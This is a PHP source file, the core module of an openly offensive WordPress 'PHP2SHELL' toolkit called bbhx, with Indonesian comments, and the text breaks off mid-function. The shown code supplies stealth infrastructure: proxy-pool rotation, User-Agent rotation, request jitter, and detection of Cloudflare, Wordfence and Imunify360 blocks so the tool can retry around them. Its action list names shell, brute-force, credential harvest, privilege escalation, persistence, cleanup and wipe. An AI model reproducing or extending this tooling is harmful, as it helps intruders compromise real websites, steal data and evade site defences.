<?php
/**
 * bbhx — core
 * helpers, output berwarna, class Http, state/verify, page helper
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ helpers
function has($hay, $needle) {
    return $hay !== null && $hay !== false && strpos((string) $hay, (string) $needle) !== false;
}
function starts_with($s, $p) {
    return strncmp((string) $s, (string) $p, strlen((string) $p)) === 0;
}
/** list option: "a,b,c" atau "@file.txt" */
function arr($v) {
    $v = trim((string) $v);
    if ($v === '') return [];
    if (starts_with($v, '@')) {
        $f = substr($v, 1);
        if (!is_file($f)) { fwrite(STDERR, "file tidak ditemukan: $f\n"); exit(1); }
        $lines = file($f, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        $out = [];
        foreach ($lines as $l) { $l = trim($l); if ($l !== '' && $l[0] !== '#') $out[] = $l; }
        return $out;
    }
    $out = [];
    foreach (explode(',', $v) as $x) { $x = trim($x); if ($x !== '') $out[] = $x; }
    return $out;
}
function record($k, $v) { global $G; $G['data'][$k] = $v; }

// ------------------------------------------------------------------ output (tema: blood & neon)
/**
 * Warna tema "blood & neon" (256-color).
 * r=merah darah, R=crimson gelap, g=hijau toxic, y=belerang, c=cyan neon, w=tulang,
 * br=abu, B=putih bold, blood=merah gelap, eye=merah menyala, toxic=hijau menyala, bone=tulang terang, ash=debu.
 */
function col($s, $c) {
    global $G;
    if (!$G['color']) return (string) $s;
    static $map = [
        'r' => '1;38;5;196', 'R' => '1;38;5;160', 'g' => '1;38;5;46', 'y' => '1;38;5;214',
        'b' => '38;5;33', 'm' => '38;5;201', 'c' => '1;38;5;51', 'w' => '38;5;231',
        'br' => '38;5;240', 'B' => '1;97',
        'blood' => '1;38;5;88', 'eye' => '1;38;5;196', 'toxic' => '1;38;5;82',
        'bone' => '38;5;255', 'ash' => '38;5;243',
    ];
    $code = $map[$c] ?? '0';
    return "\033[" . $code . 'm' . $s . "\033[0m";
}
function say($tag, $msg, $c = 'w') { global $G; if ($G['json']) return; fwrite(STDOUT, $tag . ' ' . col($msg, $c) . PHP_EOL); }
function ok($m) {
    global $G;
    if (!empty($G['selftest_active'])) $G['selftest']['checks'][] = ['ok' => true, 'msg' => (string) $m];
    say(col('  [+]', 'g'), $m, 'toxic');
}
function info($m) { say(col('  [*]', 'c'), $m, 'bone'); }
function warn($m) { say(col('  [!]', 'y'), $m, 'y'); }
function bad($m) {
    global $G;
    $G['last_bad'] = (string) $m;
    if (!empty($G['selftest_active'])) $G['selftest']['checks'][] = ['ok' => false, 'msg' => (string) $m];
    say(col('  [-]', 'r'), $m, 'r');
}
function dim($m)  { say(col('    ·', 'ash'), $m, 'br'); }
function dbg($m)  { global $G; if ($G['debug']) fwrite(STDERR, col('[dbg] ' . $m, 'br') . PHP_EOL); }

/** header seksi: "▓▒░ TITLE ░▒▓ ────────" (string, tanpa newline). */
function head_text($m) {
    $t = (string) $m;
    $plain = '  ▓▒░ ' . $t . ' ░▒▓ ';
    $pad = max(4, 76 - strlen($plain));
    return col('  ▓▒░ ', 'R') . col($t, 'r') . col(' ░▒▓ ', 'R') . col(str_repeat('─', $pad), 'blood');
}
function head($m) {
    global $G;
    if ($G['json']) return;
    fwrite(STDOUT, PHP_EOL . head_text($m) . PHP_EOL);
}

/** logo BBHX (ANSI Shadow, tanpa warna). */
function bbhx_logo_lines() {
    return [
        '██████╗ ██████╗ ██╗  ██╗██╗  ██╗',
        '██╔══██╗██╔══██╗██║  ██║╚██╗██╔╝',
        '██████╔╝██████╔╝███████║ ╚███╔╝ ',
        '██╔══██╗██╔══██╗██╔══██║ ██╔██╗ ',
        '██████╔╝██████╔╝██║  ██║██╔╝ ██╗',
        '╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝',
    ];
}

/** tengkorak ASCII (segmen [warna, teks]) — mata merah menyala. */
function bbhx_skull_lines() {
    return [
        [['R', '        ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄']],
        [['R', '      ▄██████████████████████████████████▄']],
        [['R', '     ██████████████████████████████████████']],
        [['R', '     ██████  '], ['blood', '▄▄▄▄▄'], ['R', '  ██████  '], ['blood', '▄▄▄▄▄'], ['R', '  ██████']],
        [['R', '     ██████  '], ['eye', '█████'], ['R', '  ██████  '], ['eye', '█████'], ['R', '  ██████']],
        [['R', '     ██████  '], ['blood', '▀▀▀▀▀'], ['R', '  ██████  '], ['blood', '▀▀▀▀▀'], ['R', '  ██████']],
        [['R', '      ████████████████▄▄▄▄████████████████']],
        [['R', '       ██████████████████████████████████']],
        [['R', '        ████▀█▀█▀█▀████▀█▀█▀█▀████████']],
        [['R', '         ▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀']],
    ];
}

/** banner pembuka. $skull=true buat usage/help (tengkorak + logo), false buat startup (logo doang). */
function bbhx_banner($skull = false) {
    global $G;
    if ($G['json']) return '';
    $o = PHP_EOL;
    if ($skull) {
        foreach (bbhx_skull_lines() as $segs) {
            $o .= '  ';
            foreach ($segs as $s) $o .= col($s[1], $s[0]);
            $o .= PHP_EOL;
        }
        $o .= PHP_EOL;
    }
    foreach (bbhx_logo_lines() as $i => $l) {
        $o .= '          ' . col($l, $i === 5 ? 'blood' : 'r') . PHP_EOL;
    }
    $o .= '          ' . col('▓▒░ ', 'R') . col('W O R D P R E S S  /  P H P 2 S H E L L  T O O L K I T', 'toxic') . col(' ░▒▓', 'R') . PHP_EOL;
    $o .= '          ' . col('v' . BBHX_VERSION . ' ', 'y') . col('// no trace. just root.', 'br') . PHP_EOL . PHP_EOL;
    return $o;
}

/** kotak alert dobel (string). */
function bbhx_box_text($title, array $rows = [], $c = 'g') {
    $inner = 76;
    $fit = function ($txt) use ($inner) {
        $txt = (string) $txt;
        if (strlen($txt) > $inner - 2) $txt = substr($txt, 0, $inner - 6) . '...';
        return $txt . str_repeat(' ', max(0, $inner - 2 - strlen($txt)));
    };
    $out = PHP_EOL . col('  ╔' . str_repeat('═', $inner) . '╗', $c) . PHP_EOL;
    $tp = '>> ' . strtoupper((string) $title);
    $out .= col('  ║ ', $c) . col($fit($tp), 'toxic') . col(' ║', $c) . PHP_EOL;
    $out .= col('  ╟' . str_repeat('─', $inner) . '╢', $c) . PHP_EOL;
    foreach ($rows as $k => $v) {
        $txt = is_int($k) ? (string) $v : sprintf('%-8s : %s', $k, $v);
        $out .= col('  ║ ', $c) . col($fit($txt), 'bone') . col(' ║', $c) . PHP_EOL;
    }
    $out .= col('  ╚' . str_repeat('═', $inner) . '╝', $c) . PHP_EOL;
    return $out;
}
/** kotak alert dobel: bbhx_box('ACCESS GRANTED', ['shell' => $url, ...], 'g'|'r'). */
function bbhx_box($title, array $rows = [], $c = 'g') {
    global $G;
    if ($G['json']) return;
    fwrite(STDOUT, bbhx_box_text($title, $rows, $c));
}

// ------------------------------------------------------------------ stealth & proxy (--proxy, --stealth, --delay, --jitter, --rate, --rotate-ua)
/** pool User-Agent realistis buat rotasi (--rotate-ua / --stealth). */
function bbhx_ua_pool() {
    return [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
        'Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0',
    ];
}

/** header browser-like tambahan (--stealth). */
function bbhx_stealth_headers() {
    return [
        'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language: en-US,en;q=0.9',
        'Upgrade-Insecure-Requests: 1',
    ];
}

/** normalisasi --proxy: 'host:port' -> 'http://host:port'; dukung http/https/socks4/socks4a/socks5/socks5h; null kalau invalid. */
function bbhx_proxy_norm($proxy) {
    $proxy = trim((string) $proxy);
    if ($proxy === '') return null;
    if (!preg_match('#^[a-z][a-z0-9+.-]*://#i', $proxy)) $proxy = 'http://' . $proxy;
    $p = @parse_url($proxy);
    if (!is_array($p) || empty($p['host']) || empty($p['port'])) return null;
    $scheme = strtolower($p['scheme'] ?? '');
    if (!in_array($scheme, ['http', 'https', 'socks4', 'socks4a', 'socks5', 'socks5h'], true)) return null;
    $port = (int) $p['port'];
    if ($port < 1 || $port > 65535) return null;
    return $proxy;
}

/** pasang proxy ke handle curl (dipakai Http::request + probe target mod-pe). */
function bbhx_curl_proxy($ch, $proxy) {
    $norm = bbhx_proxy_norm($proxy);
    if ($norm === null) return false;
    $p = parse_url($norm);
    $scheme = strtolower($p['scheme']);
    $types = [
        'http' => CURLPROXY_HTTP,
        'https' => defined('CURLPROXY_HTTPS') ? CURLPROXY_HTTPS : CURLPROXY_HTTP,
        'socks4' => CURLPROXY_SOCKS4,
        'socks4a' => CURLPROXY_SOCKS4A,
        'socks5' => CURLPROXY_SOCKS5,
        'socks5h' => defined('CURLPROXY_SOCKS5_HOSTNAME') ? CURLPROXY_SOCKS5_HOSTNAME : CURLPROXY_SOCKS5,
    ];
    curl_setopt($ch, CURLOPT_PROXY, $norm);
    curl_setopt($ch, CURLOPT_NOPROXY, ''); // user minta --proxy eksplisit: jangan biarkan env NO_PROXY (mis. 127.0.0.1) membypass proxy
    if (isset($types[$scheme])) curl_setopt($ch, CURLOPT_PROXYTYPE, $types[$scheme]);
    if (isset($p['user']) && $p['user'] !== '') {
        curl_setopt($ch, CURLOPT_PROXYUSERPWD, urldecode($p['user']) . ':' . urldecode($p['pass'] ?? ''));
    }
    return true;
}

/** baca file daftar proxy (satu per baris; # komentar; duplikat dibuang). Return ['proxies'=>[], 'bad'=>[], 'error'=>null|string]. */
function bbhx_proxy_pool_read($file) {
    $file = trim((string) $file);
    if ($file === '') return ['proxies' => [], 'bad' => [], 'error' => 'file proxy kosong'];
    if (!is_file($file) || !is_readable($file)) return ['proxies' => [], 'bad' => [], 'error' => 'file proxy tidak bisa dibaca: ' . $file];
    $out = []; $bad = [];
    $raw = (string) @file_get_contents($file);
    foreach (preg_split('/\r\n|\r|\n/', $raw) as $line) {
        $line = trim($line);
        if ($line === '' || $line[0] === '#') continue;
        $norm = bbhx_proxy_norm($line);
        if ($norm === null) { $bad[] = $line; continue; }
        if (!in_array($norm, $out, true)) $out[] = $norm;
    }
    if (!$out) return ['proxies' => [], 'bad' => $bad, 'error' => 'tidak ada proxy valid di ' . $file . ($bad ? ' (' . count($bad) . ' baris invalid)' : '')];
    return ['proxies' => $out, 'bad' => $bad, 'error' => null];
}

/** kumpulin semua sumber proxy dari opsi CLI: --proxy URL | --proxy @file | --proxies FILE. */
function bbhx_proxy_sources(array $opts) {
    $out = []; $bad = []; $err = null;
    $single = (isset($opts['proxy']) && $opts['proxy'] !== null) ? trim((string) $opts['proxy']) : '';
    if ($single !== '') {
        if ($single[0] === '@') {
            $r = bbhx_proxy_pool_read(substr($single, 1));
            if ($r['error'] !== null) $err = $r['error'];
            $out = array_merge($out, $r['proxies']);
            $bad = array_merge($bad, $r['bad']);
        } else {
            $n = bbhx_proxy_norm($single);
            if ($n === null) $err = $single;
            else $out[] = $n;
        }
    }
    $pf = (isset($opts['proxies']) && $opts['proxies'] !== null) ? trim((string) $opts['proxies']) : '';
    if ($pf !== '') {
        $r = bbhx_proxy_pool_read($pf);
        if ($r['error'] !== null && $err === null) $err = $r['error'];
        $out = array_merge($out, $r['proxies']);
        $bad = array_merge($bad, $r['bad']);
    }
    return ['proxies' => array_values(array_unique($out)), 'bad' => array_values(array_unique($bad)), 'error' => $err];
}

/** validasi opsi proxy sebelum request apapun. Return null (ok) atau detail error (tanpa prefix 'proxy tidak valid: '). */
function bbhx_proxy_validate_opts(array $opts) {
    if (isset($opts['proxies']) && $opts['proxies'] !== null && trim((string) $opts['proxies']) === '') return 'file proxy kosong';
    $s = bbhx_proxy_sources($opts);
    return $s['error'];
}

/** deteksi blokir/challenge WAF dari respons HTTP: cloudflare / wordfence / imunify / ratelimit / null (normal). */
function bbhx_waf_detect($code, array $headers, $body) {
    $code = (int) $code;
    if (!in_array($code, [403, 429, 503, 520, 521, 522, 523, 524], true)) return null;
    $h = [];
    foreach ($headers as $k => $v) $h[strtolower((string) $k)] = is_array($v) ? implode(',', $v) : (string) $v;
    $b = strtolower(substr((string) $body, 0, 8192));
    $server = strtolower($h['server'] ?? '');
    $cfRay = isset($h['cf-ray']);
    $cfMit = strtolower(trim((string) ($h['cf-mitigated'] ?? '')));
    $retryAfter = null;
    if (isset($h['retry-after']) && preg_match('/^\d+$/', trim($h['retry-after']))) $retryAfter = (int) trim($h['retry-after']);
    $cfBody = (strpos($b, 'just a moment') !== false || strpos($b, 'cf-browser-verification') !== false
        || strpos($b, 'cf_chl_opt') !== false || strpos($b, 'challenge-platform') !== false
        || strpos($b, 'attention required! | cloudflare') !== false || strpos($b, 'enable javascript and cookies to continue') !== false
        || strpos($b, 'cf-challenge') !== false);
    // Cloudflare: header cf-mitigated, body challenge, atau 429/503/52x lewat cf-ray
    if ($cfMit !== '' || ($cfBody && ($cfRay || strpos($server, 'cloudflare') !== false || in_array($code, [403, 429, 503], true)))
        || ($cfRay && in_array($code, [429, 503, 520, 521, 522, 523, 524], true))) {
        return ['kind' => 'cloudflare', 'reason' => $cfMit !== '' ? 'cf-mitigated: ' . $cfMit : 'cloudflare ' . $code . ($cfRay ? ' cf-ray' : ''), 'retry_after' => $retryAfter, 'code' => $code];
    }
    if (strpos($b, 'imunify') !== false || strpos($server, 'imunify') !== false) {
        return ['kind' => 'imunify', 'reason' => 'imunify360 ' . $code, 'retry_after' => $retryAfter, 'code' => $code];
    }
    if (strpos($b, 'wordfence') !== false) {
        return ['kind' => 'wordfence', 'reason' => 'wordfence ' . $code, 'retry_after' => $retryAfter, 'code' => $code];
    }
    if ($code === 429) {
        return ['kind' => 'ratelimit', 'reason' => 'HTTP 429' . ($retryAfter !== null ? ' Retry-After ' . $retryAfter . 's' : ''), 'retry_after' => $retryAfter, 'code' => $code];
    }
    return null;
}

/** init/ambil statistik HTTP global buat JSON (requests, retries, waf_events, waf_kinds, proxies). */
function bbhx_http_stats_init() {
    global $G;
    if (empty($G['http_stats']) || !is_array($G['http_stats'])) {
        $G['http_stats'] = ['requests' => 0, 'retries' => 0, 'waf_events' => 0, 'waf_kinds' => [], 'proxies' => []];
    }
    return $G['http_stats'];
}

/** tambah delta statistik HTTP (dipanggil Http::request tiap selesai). */
function bbhx_http_stats_add(array $delta) {
    global $G;
    if (empty($G['http_stats']) || !is_array($G['http_stats'])) bbhx_http_stats_init();
    $G['http_stats']['requests'] = (int) ($G['http_stats']['requests'] ?? 0) + (int) ($delta['requests'] ?? 0);
    $G['http_stats']['retries'] = (int) ($G['http_stats']['retries'] ?? 0) + (int) ($delta['retries'] ?? 0);
    foreach ((array) ($delta['waf_kinds'] ?? []) as $k) {
        $G['http_stats']['waf_events'] = (int) ($G['http_stats']['waf_events'] ?? 0) + 1;
        $G['http_stats']['waf_kinds'][$k] = (int) ($G['http_stats']['waf_kinds'][$k] ?? 0) + 1;
    }
    foreach ((array) ($delta['proxies'] ?? []) as $mp => $c) {
        if (!isset($G['http_stats']['proxies'][$mp])) $G['http_stats']['proxies'][$mp] = ['ok' => 0, 'waf' => 0, 'conn_fail' => 0];
        foreach (['ok', 'waf', 'conn_fail'] as $k) $G['http_stats']['proxies'][$mp][$k] = (int) ($G['http_stats']['proxies'][$mp][$k] ?? 0) + (int) ($c[$k] ?? 0);
    }
}

/** opsi CLI -> konfigurasi Http ($G['http']): proxy pool + delay/jitter/rate + rotasi UA + header browser + WAF adaptive. */
function bbhx_stealth_cfg(array $opts) {
    $preset = !empty($opts['stealth']);
    $src = bbhx_proxy_sources($opts);
    $pool = $src['proxies'];
    $cfg = [
        'proxy' => $pool ? $pool[0] : null,
        'proxies' => $pool,
        'proxy_bad' => count($src['bad']),
        'delay_ms' => $preset ? 60 : 0,
        'jitter_ms' => $preset ? 300 : 0,
        'rate' => 0,
        'rotate_ua' => $preset,
        'headers' => $preset,
        'ua' => (string) ($opts['ua'] ?? ''),
        'proxy_cooldown' => isset($opts['proxy_cooldown']) && $opts['proxy_cooldown'] !== null ? max(0, (int) $opts['proxy_cooldown']) : 60,
        'waf_retries' => isset($opts['waf_retries']) && $opts['waf_retries'] !== null ? max(0, (int) $opts['waf_retries']) : 2,
        'waf_backoff_ms' => isset($opts['waf_backoff']) && $opts['waf_backoff'] !== null ? max(0, (int) $opts['waf_backoff']) : 500,
    ];
    if (isset($opts['delay']) && $opts['delay'] !== null) $cfg['delay_ms'] = max(0, (int) $opts['delay']);
    if (isset($opts['jitter']) && $opts['jitter'] !== null) $cfg['jitter_ms'] = max(0, (int) $opts['jitter']);
    if (isset($opts['rate']) && $opts['rate'] !== null) $cfg['rate'] = max(0, (int) $opts['rate']);
    if (!empty($opts['rotate_ua'])) $cfg['rotate_ua'] = true;
    return $cfg;
}

/** hitung jeda (ms) sebelum request berikutnya: delay + jitter*rand + rate limit (min interval 1000/rate ms). */
function bbhx_stealth_wait_ms(array $cfg, $rand01 = null, $last_ago_ms = null) {
    $delay = max(0, (int) ($cfg['delay_ms'] ?? 0));
    $jitter = max(0, (int) ($cfg['jitter_ms'] ?? 0));
    $rate = max(0, (int) ($cfg['rate'] ?? 0));
    if ($rand01 === null) $rand01 = mt_rand() / mt_getrandmax();
    $r = max(0.0, min(1.0, (float) $rand01));
    $wait = $delay + (int) round($jitter * $r);
    if ($rate > 0) {
        $min = 1000.0 / $rate;
        if ($last_ago_ms !== null && $last_ago_ms < $min) {
            $wait = max($wait, (int) ceil($min - $last_ago_ms));
        }
    }
    return (int) $wait;
}

/** proxy buat ditampilin (password disamarkan). */
function bbhx_stealth_mask_proxy($proxy) {
    $proxy = (string) $proxy;
    if ($proxy === '') return null;
    if (preg_match('#^([a-z0-9]+://)([^/@:]+):([^/@]*)@(.+)$#i', $proxy, $m)) {
        return $m[1] . $m[2] . ':***@' . $m[4];
    }
    return $proxy;
}

/** ringkasan satu baris konfigurasi stealth ("" kalau gak ada yang aktif). */
function bbhx_http_summary(array $cfg) {
    $p = [];
    if (!empty($cfg['proxy'])) $p[] = 'proxy ' . bbhx_stealth_mask_proxy($cfg['proxy']);
    if (!empty($cfg['proxies']) && is_array($cfg['proxies']) && count($cfg['proxies']) > 1) $p[] = 'proxy-pool ' . count($cfg['proxies']);
    if (!empty($cfg['delay_ms'])) $p[] = 'delay ' . (int) $cfg['delay_ms'] . 'ms';
    if (!empty($cfg['jitter_ms'])) $p[] = 'jitter ' . (int) $cfg['jitter_ms'] . 'ms';
    if (!empty($cfg['rate'])) $p[] = 'rate ' . (int) $cfg['rate'] . '/s';
    if (!empty($cfg['rotate_ua'])) $p[] = 'rotate-ua';
    if (!empty($cfg['headers'])) $p[] = 'browser-headers';
    if (!empty($cfg['proxy']) && (int) ($cfg['waf_retries'] ?? 0) > 0) $p[] = 'waf-retries ' . (int) $cfg['waf_retries'];
    return implode(' · ', $p);
}

/** bagian "http" buat JSON (seragam di semua action). */
function bbhx_http_json(array $cfg) {
    global $G;
    $proxies = [];
    if (!empty($cfg['proxies']) && is_array($cfg['proxies'])) $proxies = array_values($cfg['proxies']);
    elseif (!empty($cfg['proxy'])) $proxies = [(string) $cfg['proxy']];
    $masked = [];
    foreach ($proxies as $p) {
        $m = bbhx_stealth_mask_proxy($p);
        if ($m !== null && !in_array($m, $masked, true)) $masked[] = $m;
    }
    $st = (isset($G['http_stats']) && is_array($G['http_stats'])) ? $G['http_stats'] : [];
    $pj = [];
    foreach ((array) ($st['proxies'] ?? []) as $mp => $c) {
        $pj[(string) $mp] = ['ok' => (int) ($c['ok'] ?? 0), 'waf' => (int) ($c['waf'] ?? 0), 'conn_fail' => (int) ($c['conn_fail'] ?? 0)];
    }
    return [
        'proxy' => $masked[0] ?? null,
        'proxies' => $masked,
        'proxy_pool' => count($masked),
        'delay_ms' => (int) ($cfg['delay_ms'] ?? 0),
        'jitter_ms' => (int) ($cfg['jitter_ms'] ?? 0),
        'rate' => (int) ($cfg['rate'] ?? 0),
        'rotate_ua' => !empty($cfg['rotate_ua']),
        'headers' => !empty($cfg['headers']),
        'proxy_cooldown' => (int) ($cfg['proxy_cooldown'] ?? 60),
        'waf_retries' => (int) ($cfg['waf_retries'] ?? 2),
        'waf_backoff_ms' => (int) ($cfg['waf_backoff_ms'] ?? 500),
        'waf' => [
            'events' => (int) ($st['waf_events'] ?? 0),
            'kinds' => (array) ($st['waf_kinds'] ?? []),
            'retries' => (int) ($st['retries'] ?? 0),
            'requests' => (int) ($st['requests'] ?? 0),
            'proxies' => $pj,
        ],
    ];
}

// ------------------------------------------------------------------ JSON seragam (semua action)
/** key data yang nentuin sukses per action (null = action read-only, sukses kalau gak fatal). */
function bbhx_json_action_key($action) {
    static $map = [
        'scan' => null, 'vuln' => 'vuln_hits', 'enum' => 'plugins', 'brute' => 'brute_hits',
        'shell' => 'shell', 'cmd' => 'cmd', 'panel' => 'panel', 'info' => 'shell_info',
        'ls' => 'ls', 'pull' => 'pull', 'push' => 'push', 'sql' => 'sql', 'dump' => 'dump',
        'wpadmin' => 'wpadmin', 'wpusers' => 'wpusers', 'wpuserdel' => 'wpuserdel',
        'wpplugins' => 'wpplugins', 'wpplugin' => 'wpplugin', 'wpthemes' => 'wpthemes',
        'wpposts' => 'wpposts', 'wppost' => 'wppost', 'wpconfig' => 'wpconfig', 'wpcli' => 'wpcli',
        'harvest' => 'harvest', 'privesc' => 'privesc', 'pivot' => 'pivot', 'persist' => 'persist',
        'cleanup' => 'cleanup', 'wipe' => 'wipe',
        'upgrade' => 'upgrade', 'ics' => 'ics_inject', 'hfe' => 'hfe', 'stack' => 'stack',
        'php2shell' => 'php2shell', 'auto' => 'auto', 'exploit' => 'auto', 'selftest' => 'selftest',
    ];
    return array_key_exists($action, $map) ? $map[$action] : null;
}

/** tentuin ok=true/false dari data yang sudah di-record (+ flag fail dari catch/validasi). */
function bbhx_json_is_ok($action, array $data, $lastBad = null) {
    global $G;
    if (!empty($G['json_ctx']['fail'])) return false;
    // target gak bisa dihubungi (HTTP code 0): scan/vuln/enum/stack dianggap gagal walau struktur data terbentuk
    if (in_array($action, ['scan', 'vuln', 'enum', 'stack'], true)
        && array_key_exists('home_code', $data) && (int) $data['home_code'] === 0) return false;
    $key = bbhx_json_action_key($action);
    if ($key === null) return true;
    if (array_key_exists($key, $data)) {
        $v = $data[$key];
        if ($v === null) return false;
        if (is_array($v) && array_key_exists('ok', $v) && (bool) $v['ok']) return true;
        // fallback cross-lane: php2shell gagal tapi wp auto (record `auto`) sukses
        if ($action === 'php2shell' && isset($data['auto']) && is_array($data['auto']) && !empty($data['auto']['ok'])) return true;
        if ($action === 'auto' || $action === 'exploit') {
            if (!is_array($v)) return false;
            if (!empty($v['dry_run'])) return true;
            if (!empty($v['shell'])) return true;
            if (isset($v['ics_inject']['status']) && $v['ics_inject']['status'] === 'ok') return true;
            if (isset($v['fallback']) && is_array($v['fallback']) && !empty($v['fallback']['ok'])) return true;
            return false;
        }
        if (is_array($v) && array_key_exists('ok', $v)) return false;
        if ($action === 'brute') return !empty($v);
        return true;
    }
    // key belum sempat di-record (mis. cmd tanpa --cmd, ics patched): gagal kalau ada bad() terakhir
    return $lastBad === null;
}

/** tandai JSON gagal (dipakai catch fatal / validasi awal); exit tetap di caller. */
function bbhx_json_fail($msg) {
    global $G;
    if (!isset($G['json_ctx']) || !is_array($G['json_ctx'])) $G['json_ctx'] = [];
    $G['json_ctx']['fail'] = true;
    $G['json_ctx']['error'] = (string) $msg;
}

/** susun dokumen JSON final: field seragam (tool, ok, action, lane, target, error, elapsed_ms, http) + data action. */
function bbhx_json_finalize() {
    global $G;
    $ctx = (isset($G['json_ctx']) && is_array($G['json_ctx'])) ? $G['json_ctx'] : [];
    $data = (isset($G['data']) && is_array($G['data'])) ? $G['data'] : [];
    $action = (string) ($ctx['action'] ?? '');
    $lastBad = $G['last_bad'] ?? null;
    $ok = bbhx_json_is_ok($action, $data, $lastBad);
    $err = $ctx['error'] ?? null;
    if ($ok) {
        $err = null;
    } elseif ($err === null) {
        $key = bbhx_json_action_key($action);
        if ($key !== null && isset($data[$key]) && is_array($data[$key]) && !empty($data[$key]['error'])) {
            $err = (string) $data[$key]['error'];
        } elseif ($lastBad !== null) {
            $err = (string) $lastBad;
        } elseif (isset($data['home_code']) && (int) $data['home_code'] === 0) {
            $le = (string) ($G['http_last_error'] ?? '');
            $err = 'target tidak bisa dihubungi' . ($le !== '' ? ': ' . $le : ' (HTTP code 0)');
        }
    }
    $http = (isset($G['http']) && is_array($G['http'])) ? $G['http'] : [];
    $out = [
        'tool' => $data['tool'] ?? ['name' => 'bbhx', 'version' => BBHX_VERSION],
        'ok' => $ok,
        'action' => $action,
        'lane' => $ctx['lane'] ?? null,
        'target' => $data['target'] ?? ($ctx['target'] ?? null),
        'error' => $err,
        'elapsed_ms' => isset($G['t_start']) ? (int) round((microtime(true) - $G['t_start']) * 1000) : 0,
        'http' => bbhx_http_json($http),
    ];
    foreach ($data as $k => $v) {
        if (!array_key_exists($k, $out)) $out[$k] = $v;
    }
    return $out;
}

/** cetak JSON sekali (idempotent; dipanggil di akhir main + register_shutdown_function buat exit() awal). */
function bbhx_json_emit() {
    global $G;
    if (empty($G['json']) || !empty($G['json_emitted'])) return;
    $G['json_emitted'] = true;
    fwrite(STDOUT, json_encode(bbhx_json_finalize(), JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE) . PHP_EOL);
}

// ------------------------------------------------------------------ HTTP
class Http {
    public $base;
    public $cookieFile;
    public $ua;
    public $timeout;
    public $proxy = null;
    public $proxies = [];
    public $proxy_idx = 0;
    public $proxy_cooldown = 60;
    public $proxy_cdown_until = [];
    public $proxy_streak = [];
    public $waf_retries = 2;
    public $waf_backoff_ms = 500;
    public $delay_ms = 0;
    public $jitter_ms = 0;
    public $rate = 0;
    public $rotate_ua = false;
    public $ua_pool = [];
    public $extra_headers = [];
    private $last_req_at = 0.0;

    public function __construct($base, $timeout = 20, $ua = '') {
        global $G;
        $this->base = rtrim($base, '/');
        $this->timeout = max(5, (int) $timeout);
        $cfg = (isset($G['http']) && is_array($G['http'])) ? $G['http'] : [];
        $proxies = [];
        if (!empty($cfg['proxies']) && is_array($cfg['proxies'])) $proxies = array_values($cfg['proxies']);
        if (!$proxies && !empty($cfg['proxy'])) $proxies = [(string) $cfg['proxy']];
        $this->proxies = [];
        foreach ($proxies as $p) {
            $n = bbhx_proxy_norm($p);
            if ($n !== null && !in_array($n, $this->proxies, true)) $this->proxies[] = $n;
        }
        $this->proxy = $this->proxies[0] ?? null;
        $this->proxy_cooldown = max(0, (int) ($cfg['proxy_cooldown'] ?? 60));
        $this->waf_retries = max(0, (int) ($cfg['waf_retries'] ?? 2));
        $this->waf_backoff_ms = max(0, (int) ($cfg['waf_backoff_ms'] ?? 500));
        $this->delay_ms = max(0, (int) ($cfg['delay_ms'] ?? 0));
        $this->jitter_ms = max(0, (int) ($cfg['jitter_ms'] ?? 0));
        $this->rate = max(0, (int) ($cfg['rate'] ?? 0));
        $this->rotate_ua = !empty($cfg['rotate_ua']);
        $this->ua_pool = bbhx_ua_pool();
        $this->extra_headers = !empty($cfg['headers']) ? bbhx_stealth_headers() : [];
        $fixed = $ua !== '' ? $ua : (string) ($cfg['ua'] ?? '');
        if ($fixed !== '') {
            $this->ua = $fixed;
            $this->rotate_ua = false; // --ua eksplisit menang atas rotasi
        } elseif ($this->rotate_ua) {
            $this->ua = $this->pick_ua();
        } else {
            $this->ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
        }
        $this->cookieFile = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_' . md5($this->base) . '.jar';
        @unlink($this->cookieFile);
    }

    /** UA buat request berikutnya (acak dari pool kalau --rotate-ua / --stealth; hindari UA yang sama kalau pool > 1). */
    public function pick_ua() {
        if ($this->rotate_ua && $this->ua_pool) {
            if ($this->ua !== '' && count($this->ua_pool) > 1) {
                $opts = array_values(array_filter($this->ua_pool, function ($u) { return $u !== $this->ua; }));
                if ($opts) return $opts[array_rand($opts)];
            }
            return $this->ua_pool[array_rand($this->ua_pool)];
        }
        return $this->ua;
    }

    /** pilih proxy buat attempt berikutnya: round-robin pool (indeks maju tiap request sukses / tiap pindah), skip yang lagi cooldown; kalau semua cooldown tunggu yang paling cepat (maks 10 dtk). */
    public function pick_proxy() {
        if (!$this->proxies) return ($this->proxy !== null && $this->proxy !== '') ? $this->proxy : null;
        if (count($this->proxies) === 1) return $this->proxies[0];
        $n = count($this->proxies);
        $now = microtime(true);
        for ($i = 0; $i < $n; $i++) {
            $idx = ($this->proxy_idx + $i) % $n;
            $p = $this->proxies[$idx];
            if (!isset($this->proxy_cdown_until[$p]) || $this->proxy_cdown_until[$p] <= $now) {
